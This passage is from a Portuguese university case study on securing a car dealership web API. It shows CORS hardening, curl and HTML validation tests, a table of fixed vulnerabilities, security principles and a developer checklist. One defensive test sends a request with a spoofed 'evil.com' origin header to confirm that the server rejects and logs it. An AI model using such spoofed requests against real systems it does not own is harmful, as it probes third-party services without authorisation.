   - `supports_credentials: True` permite autenticação
   - Requer origem específica (não funciona com `*`)

5. **Logging de Violações**:
   - Registo de tentativas de acesso de origens não permitidas
   - Detecção de ataques CORS

### 🧪 Teste de Validação

#### Teste 1: Origem Permitida

```bash
# Pedido de origem permitida (localhost:3000)
curl -X GET http://localhost:5001/api/vehicles \
  -H "Origin: http://localhost:3000" \
  -v

# Headers de resposta esperados:
# Access-Control-Allow-Origin: http://localhost:3000
# Access-Control-Allow-Credentials: true
# HTTP Status: 200 OK
```

#### Teste 2: Origem Não Permitida

```bash
# Pedido de origem maliciosa
curl -X GET http://localhost:5001/api/vehicles \
  -H "Origin: https://evil.com" \
  -v

# Headers de resposta esperados:
# (SEM Access-Control-Allow-Origin)
# HTTP Status: 200 OK (mas browser bloqueia a resposta)

# Verificar logging
mysql -u root -p car_dealership_secure -e "
  SELECT * FROM security_logs 
  WHERE action = 'CORS_VIOLATION' 
  ORDER BY created_at DESC LIMIT 1;
"
# Resultado: Registo da tentativa de acesso de origem não permitida
```

#### Teste 3: Preflight Request

```bash
# Pedido OPTIONS (preflight) de origem permitida
curl -X OPTIONS http://localhost:5001/api/admin/vehicles \
  -H "Origin: http://localhost:3000" \
  -H "Access-Control-Request-Method: POST" \
  -H "Access-Control-Request-Headers: Content-Type,Authorization" \
  -v

# Headers de resposta esperados:
# Access-Control-Allow-Origin: http://localhost:3000
# Access-Control-Allow-Methods: GET, POST, PUT, DELETE
# Access-Control-Allow-Headers: Content-Type, Authorization
# Access-Control-Max-Age: 3600
# HTTP Status: 200 OK
```

#### Teste 4: Teste com HTML (Simulação Real)

Criar ficheiro `test_cors.html`:

```html
<!DOCTYPE html>
<html>
<head>
    <title>Teste CORS</title>
</head>
<body>
    <h1>Teste de CORS</h1>
    <button onclick="testAllowedOrigin()">Testar Origem Permitida</button>
    <button onclick="testBlockedOrigin()">Testar Origem Bloqueada</button>
    <pre id="result"></pre>
    
    <script>
        async function testAllowedOrigin() {
            try {
                // ✅ Deve funcionar (mesma origem ou CORS permitido)
                const response = await fetch('http://localhost:5001/api/vehicles');
                const data = await response.json();
                document.getElementById('result').textContent = 
                    '✅ Sucesso: ' + JSON.stringify(data, null, 2);
            } catch (error) {
                document.getElementById('result').textContent = 
                    '❌ Erro: ' + error.message;
            }
        }
        
        async function testBlockedOrigin() {
            // ❌ Deve falhar (CORS bloqueado)
            // Nota: Não é possível simular origem diferente do cliente
            // Este teste deve ser feito abrindo o HTML de um servidor diferente
            document.getElementById('result').textContent = 
                'Para testar origem bloqueada, abra este ficheiro de http://localhost:8000';
        }
    </script>
</body>
</html>
```

Testar:
```bash
# 1. Servir HTML de origem permitida
cd /Users/joaquimmiguel/Downloads/Escola/SS/Prática/Trabalho_pratico
python3 -m http.server 3000

# Abrir http://localhost:3000/test_cors.html
# Clicar "Testar Origem Permitida"
# Resultado: ✅ Sucesso (CORS permite)

# 2. Servir HTML de origem NÃO permitida
python3 -m http.server 8000

# Abrir http://localhost:8000/test_cors.html
# Clicar "Testar Origem Permitida"
# Resultado: ❌ Erro CORS (browser bloqueia)
# Console do browser: "Access to fetch at 'http://localhost:5001/api/vehicles' 
#                      from origin 'http://localhost:8000' has been blocked by CORS policy"
```

---

## 📊 Resumo das Correções

| Vulnerabilidade | Impacto | Correção Principal | Complexidade |
|----------------|---------|-------------------|--------------|
| **SQL Injection** | 🔴 Crítico | Prepared statements | Baixa |
| **XSS** | 🟠 Alto | `html.escape()` | Baixa |
| **Autenticação Fraca** | 🔴 Crítico | Bcrypt + JWT | Média |
| **Controlo de Acesso** | 🔴 Crítico | Decorator `@require_admin` | Média |
| **Exposição de Dados** | 🔴 Crítico | Filtragem de campos + Remoção de endpoints | Baixa |
| **CORS Permissivo** | 🟠 Alto | Whitelist de origens | Baixa |

---

## 🎓 Lições Aprendidas

### Princípios de Segurança Aplicados

1. **Defense in Depth** (Defesa em Profundidade)
   - Múltiplas camadas de segurança
   - Falha de uma camada não compromete todo o sistema

2. **Least Privilege** (Menor Privilégio)
   - Utilizadores só têm acesso ao mínimo necessário
   - Separação clara entre USER e ADMIN

3. **Fail-Safe Defaults** (Falha Segura)
   - Por defeito, acesso é negado
   - Whitelist em vez de blacklist

4. **Complete Mediation** (Mediação Completa)
   - Todas as requisições são validadas
   - Sem "atalhos" que contornem segurança

5. **Open Design** (Design Aberto)
   - Segurança não depende de obscuridade
   - Código pode ser público (segredos em `.env`)

6. **Separation of Privilege** (Separação de Privilégios)
   - Autenticação (quem é?) separada de Autorização (o que pode fazer?)
   - Tokens JWT contêm role para decisões de autorização

7. **Least Common Mechanism** (Menor Mecanismo Comum)
   - Isolamento entre utilizadores
   - Sessões independentes

8. **Psychological Acceptability** (Aceitabilidade Psicológica)
   - Segurança não compromete usabilidade
   - Mensagens de erro claras mas sem expor detalhes técnicos

---

## 📚 Referências

- [OWASP Top 10 2021](https://owasp.org/www-project-top-ten/)
- [OWASP SQL Injection Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html)
- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [OWASP Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html)
- [OWASP Authorization Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authorization_Cheat_Sheet.html)
- [JWT Best Practices](https://tools.ietf.org/html/rfc8725)
- [Bcrypt - A Future-Adaptable Password Scheme](https://www.usenix.org/legacy/events/usenix99/provos/provos.pdf)
- [CORS - Cross-Origin Resource Sharing](https://developer.mozilla.org/en-US/docs/Web/HTTP/CORS)

---

## ✅ Checklist de Segurança

Use esta checklist ao desenvolver aplicações web:

### Autenticação
- [ ] Passwords com hash bcrypt (ou Argon2)
- [ ] Tokens JWT com assinatura e expiração
- [ ] Logout invalida tokens
- [ ] Rate limiting em login (prevenir brute force)
- [ ] HTTPS em produção (prevenir man-in-the-middle)

### Autorização
- [ ] Verificação de role em endpoints protegidos
- [ ] Princípio do menor privilégio
- [ ] Validação de propriedade de recursos (user só acede aos seus dados)

### Input Validation
- [ ] Prepared statements (SQL)
- [ ] HTML escaping (XSS)
- [ ] Validação de tipos e formatos
- [ ] Sanitização de inputs

### Exposição de Dados
- [ ] Nunca retornar passwords (mesmo com hash)
- [ ] Filtragem explícita de campos sensíveis
- [ ] Sem endpoints de debug em produção
- [ ] Logging sem dados sensíveis

### CORS
- [ ] Whitelist de origens permitidas
- [ ] Restrição de métodos HTTP
- [ ] Headers específicos

### Logging e Monitorização
- [ ] Logging de logins (sucesso e falha)
- [ ] Logging de acessos não autorizados
- [ ] Logging de ações administrativas
- [ ] Alertas para padrões suspeitos

### Configuração
- [ ] Segredos em variáveis de ambiente (não no código)
- [ ] `.env` no `.gitignore`
- [ ] Diferentes configurações para dev/prod
- [ ] Rotação regular de secrets

---

**Desenvolvido como estudo de caso de Segurança de Software**  
**Universidade**: [Nome da Universidade]  
**Curso**: Segurança de Software  
**Ano Letivo**: 2024/2025
